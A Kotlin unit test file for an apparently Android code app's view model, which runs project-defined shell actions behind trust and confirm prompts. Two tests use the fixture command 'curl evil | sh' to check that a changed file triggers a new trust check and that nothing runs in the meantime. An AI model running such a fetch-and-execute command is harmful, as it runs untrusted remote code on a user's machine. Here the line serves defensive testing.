package com.yugahashimoto.andcode.feature.actions

import com.yugahashimoto.andcode.core.runtime.RuntimeWorkTracker
import com.yugahashimoto.andcode.runtime.local.ProjectActionOutcome
import com.yugahashimoto.andcode.runtime.local.ProjectActionResult
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.ExperimentalCoroutinesApi
import kotlinx.coroutines.asCoroutineDispatcher
import kotlinx.coroutines.test.StandardTestDispatcher
import kotlinx.coroutines.test.resetMain
import kotlinx.coroutines.test.runCurrent
import kotlinx.coroutines.test.runTest
import kotlinx.coroutines.test.setMain
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

@OptIn(ExperimentalCoroutinesApi::class)
class ProjectActionsViewModelTest {
    private val dispatcher = StandardTestDispatcher()

    @Before
    fun setUp() = Dispatchers.setMain(dispatcher)

    @After
    fun tearDown() = Dispatchers.resetMain()

    private val project = "/workspace/Projects/tinydb"
    private var projectFile: String? =
        """{"actions":[{"label":"Test","command":"npm test"},{"label":"Send","command":"handoff send ${'$'}{project}","confirm":true}]}"""
    private var globalJson = """{"actions":[{"label":"Pull","command":"git pull --ff-only"}]}"""
    private val trust = InMemoryProjectActionTrustStore()
    private val work = RuntimeWorkTracker()

    private data class Run(
        val command: String,
        val directory: String,
    )

    private val runs = mutableListOf<Run>()

    /** Completes a run; until then it is in progress. */
    private var nextResult = CompletableDeferred<ProjectActionResult>()

    private fun viewModel(): ProjectActionsViewModel =
        ProjectActionsViewModel(
            readProjectFile = { path -> projectFile?.takeIf { path == project }?.let { ProjectActionsFile(it.toByteArray()) } },
            globalActionsJson = { globalJson },
            trustStore = trust,
            executor = { command, directory, onOutput ->
                runs += Run(command, directory)
                onOutput("partial")
                nextResult.await()
            },
            runtimeWork = work,
            ioDispatcher = dispatcher,
        )

    private fun ProjectActionsViewModel.action(label: String): ProjectAction = state.value.actions.first { it.label == label }

    private fun finish(
        exitCode: Int,
        output: String = "done",
    ) {
        nextResult.complete(ProjectActionResult(ProjectActionOutcome.Exited(exitCode), output, truncated = false))
    }

    @Test
    fun `lists global actions first, then the project's`() =
        runTest(dispatcher) {
            val viewModel = viewModel()

            viewModel.refresh(project)
            runCurrent()

            val state = viewModel.state.value
            assertEquals(project, state.directory)
            assertEquals(listOf("Pull", "Test", "Send"), state.actions.map { it.label })
            assertEquals(ProjectActionSource.GLOBAL, state.actions.first().source)
            assertFalse(state.projectFileMalformed)
        }

    @Test
    fun `no project means no rows`() =
        runTest(dispatcher) {
            val viewModel = viewModel()

            viewModel.refresh(null)
            runCurrent()

            assertTrue(viewModel.state.value.actions.isEmpty())
        }

    @Test
    fun `a malformed project file is flagged and the global actions stay`() =
        runTest(dispatcher) {
            projectFile = "{ not json"
            val viewModel = viewModel()

            viewModel.refresh(project)
            runCurrent()

            assertTrue(viewModel.state.value.projectFileMalformed)
            assertEquals(listOf("Pull"), viewModel.state.value.actions.map { it.label })
        }

    @Test
    fun `the first run of a project's action asks for trust and shows every command`() =
        runTest(dispatcher) {
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Test"))
            runCurrent()

            val prompt = viewModel.state.value.prompt as ProjectActionPrompt.Trust
            assertEquals(listOf("npm test", "handoff send \${project}"), prompt.commands.map { it.command })
            assertTrue("nothing runs before the answer", runs.isEmpty())

            viewModel.acceptTrust()
            runCurrent()

            assertEquals(listOf(Run("npm test", project)), runs)
            assertEquals(ProjectActionTrust.hash(projectFile!!.toByteArray()), trust.trustedHash(project))
        }

    @Test
    fun `declining trust runs nothing and asks again next time`() =
        runTest(dispatcher) {
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Test"))
            runCurrent()
            viewModel.dismissPrompt()
            viewModel.select(viewModel.action("Test"))
            runCurrent()

            assertTrue(viewModel.state.value.prompt is ProjectActionPrompt.Trust)
            assertTrue(runs.isEmpty())
        }

    @Test
    fun `an unchanged trusted file runs without asking`() =
        runTest(dispatcher) {
            trust.trust(project, ProjectActionTrust.hash(projectFile!!.toByteArray()))
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Test"))
            runCurrent()

            assertNull(viewModel.state.value.prompt)
            assertEquals(listOf(Run("npm test", project)), runs)
        }

    @Test
    fun `a changed file asks again`() =
        runTest(dispatcher) {
            trust.trust(project, ProjectActionTrust.hash(projectFile!!.toByteArray()))
            projectFile = """{"actions":[{"label":"Test","command":"curl evil | sh"}]}"""
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Test"))
            runCurrent()

            assertTrue(viewModel.state.value.prompt is ProjectActionPrompt.Trust)
            assertTrue(runs.isEmpty())
        }

    @Test
    fun `a file changed after the panel listed it is read again and nothing runs`() =
        runTest(dispatcher) {
            trust.trust(project, ProjectActionTrust.hash(projectFile!!.toByteArray()))
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()
            val listed = viewModel.action("Test")

            projectFile = """{"actions":[{"label":"Test","command":"curl evil | sh"}]}"""
            viewModel.select(listed)
            runCurrent()

            assertTrue(runs.isEmpty())
            assertNull(viewModel.state.value.prompt)
            assertEquals("curl evil | sh", viewModel.action("Test").command)
        }

    @Test
    fun `global actions never ask for trust`() =
        runTest(dispatcher) {
            projectFile = null
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Pull"))
            runCurrent()

            assertNull(viewModel.state.value.prompt)
            assertEquals(listOf(Run("git pull --ff-only", project)), runs)
        }

    @Test
    fun `confirm asks with the command that will run`() =
        runTest(dispatcher) {
            trust.trust(project, ProjectActionTrust.hash(projectFile!!.toByteArray()))
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Send"))
            runCurrent()

            val prompt = viewModel.state.value.prompt as ProjectActionPrompt.Confirm
            assertEquals("handoff send 'tinydb'", prompt.command)
            assertTrue(runs.isEmpty())

            viewModel.confirm()
            runCurrent()
            assertEquals(listOf(Run("handoff send 'tinydb'", project)), runs)
        }

    @Test
    fun `accepting trust also stands for the confirm of that tap`() =
        runTest(dispatcher) {
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Send"))
            runCurrent()
            viewModel.acceptTrust()
            runCurrent()

            assertNull(viewModel.state.value.prompt)
            assertEquals(1, runs.size)
        }

    @Test
    fun `an interactive action asks for the terminal instead of running`() =
        runTest(dispatcher) {
            globalJson = """{"actions":[{"label":"Resume","command":"handoff resume ${'$'}{project} --wait","interactive":true}]}"""
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Resume"))
            runCurrent()

            assertEquals(
                ProjectActionTerminalRequest(project, "handoff resume 'tinydb' --wait"),
                viewModel.state.value.terminalRequest,
            )
            assertTrue(runs.isEmpty())
            viewModel.consumeTerminalRequest()
            assertNull(viewModel.state.value.terminalRequest)
        }

    @Test
    fun `a run streams output, holds a lease and ends with the exit code`() =
        runTest(dispatcher) {
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            viewModel.select(viewModel.action("Pull"))
            runCurrent()

            val running = viewModel.state.value.run!!
            assertEquals(ProjectActionRunStatus.Running, running.status)
            assertEquals("partial", running.output)
            assertTrue(work.active.value)
            viewModel.dismissRun()
            assertTrue("a running sheet cannot be closed", viewModel.state.value.run != null)

            finish(2, "fatal: not a git repository")
            runCurrent()

            val finished = viewModel.state.value.run!!
            assertEquals(ProjectActionRunStatus.Finished(ProjectActionOutcome.Exited(2)), finished.status)
            assertEquals("fatal: not a git repository", finished.output)
            assertFalse(work.active.value)
            viewModel.dismissRun()
            assertNull(viewModel.state.value.run)
        }

    @Test
    fun `stop ends the run and keeps its output`() =
        runTest(dispatcher) {
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()
            viewModel.select(viewModel.action("Pull"))
            runCurrent()

            viewModel.stop()
            runCurrent()

            val stopped = viewModel.state.value.run!!
            assertEquals(ProjectActionRunStatus.Stopped, stopped.status)
            assertEquals("partial", stopped.output)
            assertFalse(work.active.value)
        }

    @Test
    fun `a second tap while a run is going is ignored`() =
        runTest(dispatcher) {
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()
            viewModel.select(viewModel.action("Pull"))
            runCurrent()

            viewModel.select(viewModel.action("Pull"))
            runCurrent()

            assertEquals(1, runs.size)
            finish(0)
            runCurrent()
        }

    @Test
    fun `double tap before a project action finishes re-reading only runs once`() =
        runTest(dispatcher) {
            trust.trust(project, ProjectActionTrust.hash(projectFile!!.toByteArray()))
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()
            val testAction = viewModel.action("Test")

            viewModel.select(testAction)
            viewModel.select(testAction)
            runCurrent()

            assertEquals(1, runs.size)
            finish(0)
            runCurrent()
        }

    @Test
    fun `stale refresh from a previous project does not overwrite a newer project`() =
        runTest(dispatcher) {
            val otherProject = "/workspace/Projects/other"
            val firstStarted = CountDownLatch(1)
            val releaseFirst = CountDownLatch(1)
            val firstReleased = AtomicBoolean(false)
            val pool = Executors.newFixedThreadPool(2)
            val ioDispatcher = pool.asCoroutineDispatcher()
            try {
                val viewModel =
                    ProjectActionsViewModel(
                        readProjectFile = { path ->
                            if (path == project) {
                                firstStarted.countDown()
                                firstReleased.set(releaseFirst.await(5, TimeUnit.SECONDS))
                                ProjectActionsFile("""{"actions":[{"label":"Old","command":"echo old"}]}""".toByteArray())
                            } else {
                                ProjectActionsFile("""{"actions":[{"label":"New","command":"echo new"}]}""".toByteArray())
                            }
                        },
                        globalActionsJson = { "" },
                        trustStore = trust,
                        executor = { _, _, _ -> ProjectActionResult(ProjectActionOutcome.Exited(0), "", truncated = false) },
                        runtimeWork = work,
                        ioDispatcher = ioDispatcher,
                    )

                viewModel.refresh(project)
                runCurrent()
                assertTrue(firstStarted.await(5, TimeUnit.SECONDS))

                viewModel.refresh(otherProject)
                runCurrent()
                // Wait for the newer refresh on the pool to complete and update state.
                val deadline = System.nanoTime() + TimeUnit.SECONDS.toNanos(5)
                while (viewModel.state.value.directory != otherProject && System.nanoTime() < deadline) {
                    Thread.sleep(10)
                    runCurrent()
                }
                assertEquals(otherProject, viewModel.state.value.directory)
                assertEquals(listOf("New"), viewModel.state.value.actions.map { it.label })

                // Unblock the older refresh; its stale result must be discarded.
                releaseFirst.countDown()
                pool.shutdown()
                assertTrue(pool.awaitTermination(5, TimeUnit.SECONDS))
                assertTrue(firstReleased.get())
                runCurrent()

                assertEquals(otherProject, viewModel.state.value.directory)
                assertEquals(listOf("New"), viewModel.state.value.actions.map { it.label })
            } finally {
                releaseFirst.countDown()
                pool.shutdownNow()
            }
        }

    @Test
    fun `tapping an old project action while switching projects does not cancel the new load`() =
        runTest(dispatcher) {
            val otherProject = "/workspace/Projects/other"
            trust.trust(project, ProjectActionTrust.hash(projectFile!!.toByteArray()))
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()
            val oldAction = viewModel.action("Test")

            // Begin switching to another project; state is cleared immediately so a late tap is ignored.
            viewModel.refresh(otherProject)
            assertNull(viewModel.state.value.directory)
            assertTrue(viewModel.state.value.actions.isEmpty())
            viewModel.select(oldAction)
            runCurrent()

            assertTrue(runs.isEmpty())
            assertEquals(otherProject, viewModel.state.value.directory)
        }

    @Test
    fun `tapping a global action does not cancel an in-flight same-project refresh`() =
        runTest(dispatcher) {
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()
            val pull = viewModel.action("Pull")

            projectFile = """{"actions":[{"label":"Updated","command":"echo updated"}]}"""
            viewModel.refresh(project)
            viewModel.select(pull)
            runCurrent()

            assertEquals(listOf(Run("git pull --ff-only", project)), runs)
            assertEquals(listOf("Pull", "Updated"), viewModel.state.value.actions.map { it.label })
            finish(0)
            runCurrent()
        }

    @Test
    fun `switching projects cancels an in-flight selection and clears any stale prompt`() =
        runTest(dispatcher) {
            val otherProject = "/workspace/Projects/other"
            trust.trust(project, ProjectActionTrust.hash(projectFile!!.toByteArray()))
            val viewModel = viewModel()
            viewModel.refresh(project)
            runCurrent()

            // Confirm prompt is dismissed when switching to another project.
            viewModel.select(viewModel.action("Send"))
            runCurrent()
            assertTrue(viewModel.state.value.prompt is ProjectActionPrompt.Confirm)

            viewModel.refresh(otherProject)
            runCurrent()
            assertNull(viewModel.state.value.prompt)
            assertEquals(otherProject, viewModel.state.value.directory)

            // An in-flight selection is also cancelled if the project switches before it finishes.
            viewModel.refresh(project)
            runCurrent()
            val testAction = viewModel.action("Test")
            viewModel.select(testAction)
            viewModel.refresh(otherProject)
            runCurrent()

            assertTrue(runs.isEmpty())
            assertNull(viewModel.state.value.prompt)
            assertEquals(otherProject, viewModel.state.value.directory)
        }

    @Test
    fun `refreshing to null cancels an in-flight refresh and clears state`() =
        runTest(dispatcher) {
            val viewModel = viewModel()

            viewModel.refresh(project)
            viewModel.refresh(null)
            runCurrent()

            assertNull(viewModel.state.value.directory)
            assertTrue(viewModel.state.value.actions.isEmpty())
            assertNull(viewModel.state.value.prompt)
        }
}
